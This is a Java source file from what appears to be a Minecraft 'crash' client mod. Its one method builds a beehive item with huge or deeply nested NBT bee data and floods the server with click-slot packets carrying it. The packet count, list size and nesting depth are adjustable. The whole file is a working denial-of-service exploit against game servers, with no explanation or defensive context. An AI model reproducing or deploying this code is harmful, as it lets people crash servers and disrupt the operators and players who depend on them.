package com.baosmp.baocrashv10.modules;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import net.minecraft.item.ItemStack; import net.minecraft.item.Items;
import net.minecraft.nbt.NbtCompound; import net.minecraft.nbt.NbtList;
import net.minecraft.network.packet.c2s.play.ClickSlotC2SPacket;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.component.DataComponentTypes; import net.minecraft.component.type.NbtComponent;
import com.baosmp.baocrashv10.helpers.PacketHelper;
public class Echo1 {
    public static void send(int packets, int size, int depth, String type) {
        NbtCompound stackTag = new NbtCompound(); NbtList beesList = new NbtList();
        if (type.equalsIgnoreCase("netty1")) {
            NbtCompound beeTag = new NbtCompound(); NbtCompound entityData = new NbtCompound();
            entityData.putString("id", "minecraft:bee"); entityData.putFloat("Health", 10.0f);
            entityData.putByte("HasNectar", (byte) 1); entityData.putByte("HasStung", (byte) 0);
            beeTag.put("EntityData", entityData); beeTag.putInt("MinOccupationTicks", 2400); beeTag.putInt("TicksInHive", 1000);
            for (int i = 0; i < size; i++) beesList.add(beeTag);
            stackTag.put("Bees", beesList); stackTag.putString("id", "minecraft:beehive");
        } else if (type.equalsIgnoreCase("netty2")) {
            NbtCompound blockEntityTag = new NbtCompound(); blockEntityTag.putString("id", "minecraft:beehive");
            for (int i = 0; i < size; i++) {
                NbtCompound beeEntry = new NbtCompound(); NbtCompound entityData = new NbtCompound();
                entityData.putString("id", "minecraft:bee"); entityData.putFloat("Health", 10.0f); entityData.putByte("HasNectar", (byte) 1);
                beeEntry.put("EntityData", entityData); beeEntry.putInt("MinOccupationTicks", 1); beeEntry.putInt("TicksInHive", 1);
                beesList.add(beeEntry);
            }
            blockEntityTag.put("Bees", beesList); stackTag.put("BlockEntityTag", blockEntityTag);
        } else if (type.equalsIgnoreCase("main1")) {
            for (int i = 0; i < size; i++) {
                NbtCompound entityData = new NbtCompound(); NbtCompound current = entityData;
                for (int j = 0; j < depth; j++) { NbtCompound next = new NbtCompound(); next.put("nested", new NbtCompound()); current.put("deeplyNested", next); current = next; }
                entityData.putString("id", "minecraft:bee"); entityData.putFloat("Health", 10.0f);
                NbtCompound beeTag = new NbtCompound(); beeTag.put("EntityData", entityData); beesList.add(beeTag);
            }
            stackTag.put("Bees", beesList); stackTag.putString("id", "minecraft:beehive");
        } else {
            NbtCompound blockEntityTag = new NbtCompound();
            for (int i = 0; i < size; i++) beesList.add(new NbtCompound());
            blockEntityTag.put("Bees", beesList); stackTag.put("BlockEntityTag", blockEntityTag);
        }
        ItemStack stack = new ItemStack(Items.BEEHIVE);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(stackTag));
        for (int i = 0; i < packets; i++) PacketHelper.send(new ClickSlotC2SPacket(0, 0, 20, 0, SlotActionType.PICKUP_ALL, stack, Int2ObjectMaps.emptyMap()));
    }
}